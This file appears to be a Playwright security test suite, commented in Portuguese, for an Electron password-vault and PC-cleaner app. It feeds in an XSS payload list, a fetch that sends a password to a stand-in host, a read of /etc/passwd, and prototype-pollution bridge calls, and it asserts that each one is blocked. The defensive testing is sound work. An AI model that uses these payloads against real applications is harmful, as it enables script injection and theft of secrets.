import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { after, before, test } from 'node:test';
import { _electron, type ElectronApplication, type Page } from 'playwright-core';

// O invasor dentro da janela: tenta rodar código pelo que aparece na tela e, já com a tela tomada, tenta sair dela.
// Precisa de "npm run construir" antes. No Linux, rode com xvfb-run.

const raiz = path.resolve(import.meta.dirname, '../..');
const electron = path.join(raiz, 'node_modules/electron/dist', process.platform === 'win32' ? 'electron.exe' : 'electron');
const temp = fs.mkdtempSync(path.join(os.tmpdir(), 'pc-cleaner-invasor-'));
let app: ElectronApplication;
let w: Page;
const alertas: string[] = [];

before(async () => {
	app = await _electron.launch({
		executablePath: electron,
		args: [...(process.platform === 'linux' ? ['--no-sandbox'] : []), raiz, '--demo'],
		env: { ...process.env, TMPDIR: temp, TEMP: temp, TMP: temp },
	});
	w = await app.firstWindow();
	w.setDefaultTimeout(20_000);
	w.on('dialog', (d) => (alertas.push(d.message()), void d.dismiss()));
	const lugar = w.locator('.codigo', { hasText: '-' });
	await lugar.waitFor();
	const codigo = (await lugar.innerText()).trim();
	await w.getByRole('button', { name: 'Já anotei' }).click();
	await w.locator('.codigo-final').fill(codigo.slice(-5));
	await w.getByRole('button', { name: 'Criar senha mestra' }).click();
	await w.locator('dialog').waitFor({ state: 'detached' });
});
after(async () => {
	await app.close();
	fs.rmSync(temp, { recursive: true, force: true });
});
const aba = (nome: string) => w.getByRole('navigation', { name: 'Abas' }).getByRole('button', { name: nome, exact: true }).click();
type Janela = typeof globalThis & { hackeado?: number; ponte: Record<string, (...a: unknown[]) => Promise<unknown>> };

const XSS = [
	'<img src=x onerror="window.hackeado=1;alert(1)">',
	'"><svg onload=window.hackeado=1>',
	'javascript:window.hackeado=1//',
	'{{constructor.constructor("window.hackeado=1")()}}',
	'</script><script>window.hackeado=1</script>',
	'\u202E<b>x</b>',
];

test('XSS: texto com código em senhas, apelidos e buscas aparece como texto', async () => {
	await aba('Senhas');
	for (const x of XSS)
		await w.evaluate(
			(t) => (globalThis as Janela).ponte.chamar!('salvarSenha', { nome: t, usuario: t, site: t, notas: t, senha: `Senha-${t}` }),
			x,
		);
	await aba('Painel');
	await aba('Senhas');
	await w.getByText(XSS[0]!).first().waitFor();
	await aba('Rede');
	await w.getByRole('button', { name: /^Procurar (aparelhos|de novo)/ }).click();
	await w.getByRole('button', { name: 'Apelido de 192.168.0.47' }).click();
	await w.getByLabel('Como você chama esse aparelho').fill(XSS[0]!);
	await w.getByRole('button', { name: 'Salvar', exact: true }).click();
	await w
		.getByRole('row', { name: /192\.168\.0\.47/ })
		.getByText('<img src=x')
		.waitFor();
	for (const nome of ['Programas', 'Extensões', 'Firewall', 'Segurança', 'Erros']) {
		await aba(nome);
		const busca = w.getByRole('searchbox').or(w.locator('input[type=search], input[placeholder*="uscar"]')).first();
		if (await busca.count()) await busca.fill(XSS[0]!);
	}
	await w.waitForTimeout(300);
	assert.equal(await w.evaluate(() => (globalThis as Janela).hackeado), undefined);
	assert.equal(await w.locator('img[src="x"], svg[onload]').count(), 0);
	assert.deepEqual(alertas, []);
});

test('tela tomada: código de fora não roda, e nada sai para a internet', async () => {
	// O que um defeito de XSS conseguiria pôr na página. A regra de conteúdo tem de barrar cada um.
	const r = await w.evaluate(async () => {
		const g = globalThis as Janela;
		const d = document.createElement('div');
		d.innerHTML = '<img src="x" onerror="window.hackeado=1"><a id="l" href="javascript:window.hackeado=1">x</a>';
		document.body.append(d);
		const s = document.createElement('script');
		s.textContent = 'window.hackeado=1';
		document.body.append(s);
		const b = document.createElement('script');
		b.src = URL.createObjectURL(new Blob(['window.hackeado=1']));
		document.body.append(b);
		const i = document.createElement('iframe');
		i.srcdoc = '<script>parent.hackeado=1</script>';
		document.body.append(i);
		(d.querySelector('#l') as HTMLElement).click();
		const tentar = async (f: () => unknown) => {
			try {
				await f();
				return 'passou';
			} catch {
				return 'barrado';
			}
		};
		const saida = {
			// Fora da hora do teste, porque a ferramenta de teste libera o eval enquanto roda.
			eval: await new Promise((ok) =>
				setTimeout(() => {
					try {
						// eslint-disable-next-line no-new-func, @typescript-eslint/no-implied-eval, @typescript-eslint/no-unsafe-call
						new Function('window.hackeado=1')();
						ok('passou');
					} catch {
						ok('barrado');
					}
				}, 50),
			),
			fetch: await tentar(() => fetch('https://example.com/?senha=x')),
			arquivo: await tentar(() => fetch('file:///etc/passwd')),
			worker: await tentar(
				() =>
					new Promise((_ok, falha) => {
						const t = new Worker(URL.createObjectURL(new Blob(['postMessage(1)'])));
						t.onerror = falha;
						t.onmessage = _ok;
					}),
			),
			ws: await tentar(
				() =>
					new Promise((ok, falha) => {
						const x = new WebSocket('wss://example.com');
						x.onopen = ok;
						x.onerror = falha;
					}),
			),
			janela: window.open('https://example.com') === null ? 'barrado' : 'passou',
			node: typeof (g as { require?: unknown }).require + typeof (g as { process?: unknown }).process,
			ponte: Object.keys(g.ponte).sort().join(),
		};
		await new Promise((ok) => setTimeout(ok, 500));
		for (const e of [d, s, b, i]) e.remove();
		return { ...saida, hackeado: g.hackeado };
	});
	assert.deepEqual(r, {
		eval: 'barrado',
		fetch: 'barrado',
		arquivo: 'barrado',
		worker: 'barrado',
		ws: 'barrado',
		janela: 'barrado',
		node: 'undefinedundefined',
		ponte: 'aoIr,aoMudarConfig,aoProgredir,chamar',
		hackeado: undefined,
	});
});

test('tela tomada: a ponte recusa o que não é operação, e senha trancada não sai', async () => {
	const r = await w.evaluate(async () => {
		const { chamar } = (globalThis as Janela).ponte;
		const saida: string[] = [];
		for (const n of ['__proto__', 'constructor', 'toString', 'hasOwnProperty', '', 'script', 'rodar', null, {}, ['senhas']])
			await chamar!(n).then(
				() => saida.push(`passou ${JSON.stringify(n)}`),
				() => {},
			);
		await chamar!('trancarCofre');
		for (const n of [
			'senhas',
			'verSenha',
			'copiarSenha',
			'salvarCopiaCofre',
			'importarSenhas',
			'trocarSenhaMestra',
			'desligarCopiaAutomatica',
			'ligarCopiaAutomatica',
			'excluirSenha',
		]) {
			const x = (await chamar!(n, 'a', 'a')) as { ok: boolean };
			if (x.ok) saida.push(`trancado e passou ${n}`);
		}
		return saida;
	});
	assert.deepEqual(r, []);
});

test('tamanho do texto: em 150% e na janela menor, nada estoura para o lado', async () => {
	await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows()[0]!.setContentSize(900, 600));
	await aba('Configurações');
	await w.getByLabel('Tamanho do texto').selectOption('150');
	for (
		let i = 0;
		i < 40 && (await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows()[0]!.webContents.getZoomFactor())) !== 1.5;
		i++
	)
		await w.waitForTimeout(50);
	const largos: string[] = [];
	const nomes = await w.getByRole('navigation', { name: 'Abas' }).getByRole('button').allInnerTexts();
	for (const nome of nomes
		.map((n) => n.trim())
		.filter((n) => !n.startsWith('Versão') && !['Sair do app', 'Limpar', 'Desempenho', 'Proteger'].includes(n))) {
		await aba(nome);
		await w.waitForTimeout(250);
		if (process.env.FOTOS) {
			// A foto do Playwright não acompanha o zoom.
			const png = await app.evaluate(async ({ BrowserWindow }) =>
				(await BrowserWindow.getAllWindows()[0]!.capturePage()).toPNG().toString('base64'),
			);
			fs.writeFileSync(path.join(process.env.FOTOS, `150-${nome}.png`), Buffer.from(png, 'base64'));
		}
		const [conteudo, janela] = await w.evaluate(() => [document.documentElement.scrollWidth, innerWidth]);
		if (conteudo > janela + 1) largos.push(`${nome}: ${conteudo} em ${janela}`);
	}
	assert.deepEqual(largos, []);
	await app.evaluate(({ BrowserWindow }) =>
		BrowserWindow.getAllWindows()[0]!.webContents.sendInputEvent({ type: 'keyDown', keyCode: '0', modifiers: ['control'] }),
	);
	await aba('Configurações');
	for (let i = 0; i < 40 && (await w.getByLabel('Tamanho do texto').inputValue()) !== '100'; i++) await w.waitForTimeout(50);
	assert.equal(await w.getByLabel('Tamanho do texto').inputValue(), '100');
});
